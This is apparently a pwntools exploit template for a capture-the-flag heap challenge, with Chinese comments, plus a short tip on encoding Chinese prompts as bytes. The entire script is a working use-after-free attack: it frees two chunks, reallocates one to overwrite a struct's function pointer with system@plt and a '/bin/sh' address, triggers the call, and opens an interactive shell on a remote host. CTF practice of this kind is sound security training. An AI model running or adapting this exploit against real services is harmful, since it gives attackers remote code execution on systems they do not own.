from pwn import *

# 适用：UAF 堆题 —— delete 不置空，free 后指针仍可 edit/show；结构体里存函数指针
context(arch='amd64', os='linux', log_level='info')

HOST = 'HOST'
PORT = 9999
S = 0x10                 # 结构体大小
BINSH = 0x602010         # 程序里写死的 "/bin/sh"（按题改）
SYSTEM = 0x4007a0        # system@plt（按题改）

elf = ELF('./chal')
p = remote(HOST, PORT)


def add(size, data):
    p.sendlineafter(b'choice', b'1')
    p.sendlineafter(b'size', str(size).encode())
    p.sendafter(b'content', data)


def delete(idx):
    p.sendlineafter(b'choice', b'2')
    p.sendlineafter(b'index', str(idx).encode())


def show(idx):
    p.sendlineafter(b'choice', b'3')
    p.sendlineafter(b'index', str(idx).encode())


add(S, b'A' * S)
add(S * 3, b'B' * S * 3)          # 内容进 0x40 档
delete(0)                          # ptr[0] 悬空
delete(1)
add(S, flat([BINSH, SYSTEM]))      # 内容落回结构体 0，把函数指针改成 system
show(0)                            # 触发

p.interactive()

# ── 小抄：中文提示必须 .encode() ──────────────────────────────
# b'请选择操作：'         ❌ SyntaxError：bytes 字面量只允许 ASCII
# '请选择操作：'.encode()  ✅ 先 str 再编码成 bytes（默认 utf-8）
